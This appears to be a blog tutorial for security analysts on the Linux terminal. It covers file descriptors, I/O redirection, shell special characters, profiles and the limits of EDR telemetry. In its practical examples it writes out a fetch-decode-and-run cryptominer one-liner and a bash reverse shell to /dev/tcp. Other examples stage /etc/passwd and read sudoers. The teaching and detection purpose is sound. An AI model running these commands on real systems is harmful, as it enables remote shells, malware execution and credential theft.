---
layout: series
title: The Linux Terminal
permalink: /linux-overview/terminal/
series: Linux for Security Analysts
weight: 4.0
---

## Overview

* The Command Execution Process
* File Descriptors
* Special Characters
* Practical Examples

### Common Shells

There are many, many types of shells available to Linux and macOS users, but security analysts often see just a few of the most common:

* **sh**: Bourne Shell - One of the original shells, which defined a lot of the syntax and scripting language used today
* **bash**: Bourne Again Shell - Probably the most common shell after `sh`
* **busybox**: Busybox - Commonly used on OT devices and small microcontrollers, because it bundles many tools into built-in commands
* **zsh**: Z Shell - The default shell on macOS hosts, so if you see this and aren't sure of the OS, it's likely an Apple device
* **ash**: Almquist Shell
* **dash**: Debian Almquist Shell

## The Command Execution Process

In a normal application, command execution typically follows the pattern:

1. User inputs command
2. Shell resolves command to a binary and prepares to execute
3. Shell forks itself into a new child process
4. Shell passes command to child process and executes the binary
5. Child process executes its application
6. Child exits and returns a code to its parent shell
7. Shell prompts user for a new command

This doesn't cover background jobs or anything fancy - just a basic call to a basic application.

## File Descriptors

File descriptors are numeric representations of file handles specific to a process.
Calls to the `openat` syscall will return these to the process for further actions, such as writing and deleting files.

### I/O Redirection

Input/Output redirection hearkens back to one of the core UNIX tenants: write programs to work together.
By attaching the output of one program to the input of another, we instantly achieve this.

While redirection is commonly seen in shell commands, EDRs cannot easily record them unless they are wrapped in a `sh -c` command.
This is because redirection in this manner is actually a function of the shell process,
not a behavior that can be interpreted by the kernel, where EDRs watch for signals.

There are some standard redirection symbols used across shells:

#### Pipes

**Symbol**: `|`

Anonymous pipes link STDOUT from one process to STDIN of a second process, and they allow simple tools to accomplish complex tasks.
See my section on pipes in [The Linux Filesystem](/linux-overview/linux-filesystem/)
for a look into how they're represented on the filesystem.

Searching for the term "root" in the `/var/log/auth.log` file via pipe redirection:

```sh
$ cat /var/log/auth.log | grep "root"
```

#### Output Redirection

**Symbols**: `>` (overwrite) and `>>` (append)

By default, this modifies a process's STDOUT stream (FD 1) from a terminal (usually a `/dev/tty` or `/dev/pts` device)
to the file specified on the right of the symbol. If a number is prepended to the symbol, the modified descriptor
changes from 1 to whatever number is on the left of the symbol.

Overwriting an SSH `authorized_keys` file with an empty string:

```sh
$ echo "" > ~/.ssh/authorized_keys
```

Ignoring errors while searching for configuration files:

```sh
$ find / -name '*.conf' 2>/dev/null
```

#### Input Redirection

**Symbols**: `<` (input) and `<</<<<` (here-doc)

By default, this modifies a process's STDIN stream (FD 0) from a terminal (usually a `/dev/tty` or `/dev/pts` device)
to the file specified on the right of the symbol. Just like output redirection, if a number is prepended, the
modified descriptor changes from 0 to whatever number is on the left.

[Here-docs](https://tldp.org/LDP/abs/html/here-docs.html) are also a special form of input redirection for multi-line inputs.
They work with, and look like, temporary files in endpoint telemetry - often with a pattern like `/tmp/sh-td-{random_numbers}`.

Displaying local user accounts:

```sh
$ cat </etc/passwd
```

Using a here-doc to echo data. A sentinel value is used as the symbol immediately following the redirect.
In the example below, the value `EOF` is used to signal when we are done with our input.

```sh
$ cat <<EOF
> line 1
> line 2
> line 3
> EOF
```

This command prints

```txt
line 1
line 2
line 3
```

#### Complex Redirects

Redirection symbols can be combined and chained in the same command, so
we can get some fairly complex activity chains with just a few redirects:

Searching the SSH config for a specific value. Endpoint data only shows `cat` and `grep "PermitRootLogin"` separately.

```sh
$ cat </etc/ssh/sshd_config | grep "PermitRootLogin"
```

Staging passwd in a temporary directory. Endpoint data only shows `cat`.

```sh
$ cat </etc/passwd > /tmp/passwd.tmp
```

Using a non-standard descriptor to search the `sudoers` file for a specific value.
Endpoint data only shows `grep "NOPASSWD"`, because `exec` is also a shell function, not a distinct binary.

```sh
$ exec 3</etc/sudoers; grep "NOPASSWD" <&3
```

### Per-Process File Descriptors

In a typical Linux shell, new processes get a standard set of file descriptors: `0`, `1`, and `2`.
These descriptors correspond to Standard Input (STDIN), Standard Output (STDOUT), and Standard Error (STDERR), respectively.

| FD | Purpose | Description |
| -- | -- | -- |
| 0 | STDIN | Data stream for reading from |
| 1 | STDOUT | Data stream for writing process output to |
| 2 | STDERR | Data stream for writing errors to |

Processes can create additional descriptors for whatever they need. For example, `bash` will
also ensure children inherit a descriptor from their parent process; specifically, they inherit file descriptor #5.

All of a process's open file descriptors can be read from the `/proc/$PID/fd/` directory:

```sh
$ sh -c "sleep 20 2>/tmp/sleep.out" &
[1] 7492
$ ls -l /proc/7492/fd
total 0
lrwx------ 1 user user 64 Sep 28 03:52 0 -> /dev/tty1
lrwx------ 1 user user 64 Sep 28 03:52 1 -> /dev/tty1
lrwx------ 1 user user 64 Sep 28 03:52 2 -> /tmp/sleep.out
```

#### Common Process Streams

When it comes to process streams, there are some common values we will see:

| Path | Type | Description |
| -- | -- | -- |
| `/dev/null` | Special Device | Essentially a blackhole of nothingness. Often used to hide errors |
| `/dev/zero` | Special Device | Just bytes of 0s. Can be used to overwrite data, such as in ransomware cases |
| `/dev/ttyN` | Terminal | A terminal device, such as a screen or pseudo-terminal, for users to view outputs |
| `/dev/pts/N` | Terminal | A terminal device, such as a screen or pseudo-terminal, for users to view outputs |
| `socket:[inode]` | Socket | A network socket for IPC across hosts. Observed in reverse shells |
| `pipe:[inode]` | Pipe | An in-memory object for IPC across processes. |

Sockets are interesting, because they are often referenced on the command line like `/dev/tcp/<host>/<ip>`, but
when examining the corresponding procfs entry, we see these `socket:[inode]` labels.
As always, there is a great StackOverflow answer explaining this as well: [https://stackoverflow.com/a/52302763](https://stackoverflow.com/a/52302763).

## Special Shell Characters

In addition to redirects, there are some more special shell characters we need to be aware of.
These typically will not appear in EDR telemetry unless encased in a `sh -c` command, because the shell itself
handles interpreting these symbols. The kernel does not.

| Symbol | Description |
| -- | -- |
| `;` | Substitute for newlines. Run cmd2 after cmd1 completes |
| `&` | Create a job (background process). Return to shell immediately |
| `&&` | Run cmd2 if cmd1 completes successfully |
| `||` | Run cmd2 if cmd1 does not successfully complete |
| `$()` | Executes the command inside the parentheses |
| \`\` | Same as `$()` |

For example, installing a new application and reporting success or failure depends on interpreting success codes effectively with `&&` and `||`.

Endpoint telemetry would show just `apt install -y firefox`, because everything to the right of it is handled directly by the shell.

```sh
$ apt install -y firefox && echo "Successfully installed" || exit 1
```

## Shell Profiles

Similar to Windows PowerShell, each common Linux shell follows a similar user profile concept.
The idea is to allow users to customize their own terminal experience by auto-executing commands,
and these profiles are almost always written as hidden files inside each user's home directory.

Typical shell profiles follow one of the following conventions:
* `.<shell>rc`
* `.<shell>_profile`

Examples include `.bashrc`, `.bash_profile`, `.zshrc`.

Prevalence in environments, processes appearing together, and execution timestamps spanning <1s
after a shell process starts are good indicators that a profile executes a particular command.

## Practical Examples

### Downloading and Deobfuscating a Cryptominer

[Threat Hunting in Linux for Indicators of Rocke Cryptojacking](https://www.zscaler.com/blogs/cybersecurity-best-practices/rocke-cryptominer)

```sh
$ (curl -fsSL $URL || wget -q -O- $URL) | base64 -d | /bin/bash
```

1. The shell attempts to `curl` the URL containing a malicious pastebin page
2. `curl` fails because it doesn't exist on the host
3. The shell catches the error returned and attempts to `wget` get the URL instead
4. `wget` is found and successfully downloads the cryptominer via pastebin
5. `wget` outputs the miner script to `base64`
6. `base64` decodes the contents and outputs to an instance of `bash`
7. The second `bash` reads & executes commands from STDIN

### A Simple Reverse Shell

[Hypothetical Me's One Line Reverse Shell in Bash](https://hypothetical.me/post/reverse-shell-in-bash/)

```sh
$ bash -i >& /dev/tcp/10.0.0.1/8080 0>&1
```

1. The parent shell opens a socket to `tcp://10.0.0.1:8080`
3. The parent shell forks a new process to get its own file descriptors
2. The child gets both STDOUT and STDERR assigned to the socket (`>&`)
3. The child gets STDIN assigned to what STDOUT is (`0>&1`)
4. The child now execs the command to create an interactive shell (`bash -i`)

Endpoint telemetry will only show `bash -i` and network connections to the TCP host - not the redirection symbols.

## Further Reading

Some aspects of this article were also covered by my friend and former coworker Madhav Nakar in
[The detection engineer’s guide to Linux](https://www.zscaler.com/blogs/cybersecurity-best-practices/detection-engineer-guide-to-linux).

## Sources

* [TLDP Chapter 20. I/O Redirection](https://tldp.org/LDP/abs/html/io-redirection.html)
* [Bash FD5 Inheritance](https://groups.google.com/g/gnu.bash.bug/c/E5Vdqv3tO1w?pli=1)
* [GNU.org Redirection](https://www.gnu.org/software/bash/manual/html_node/Redirections.html)
* [My prior blog post on detecting process streams](https://www.zscaler.com/blogs/cybersecurity-best-practices/process-streams)
* [ExplainShell](https://explainshell.com/)
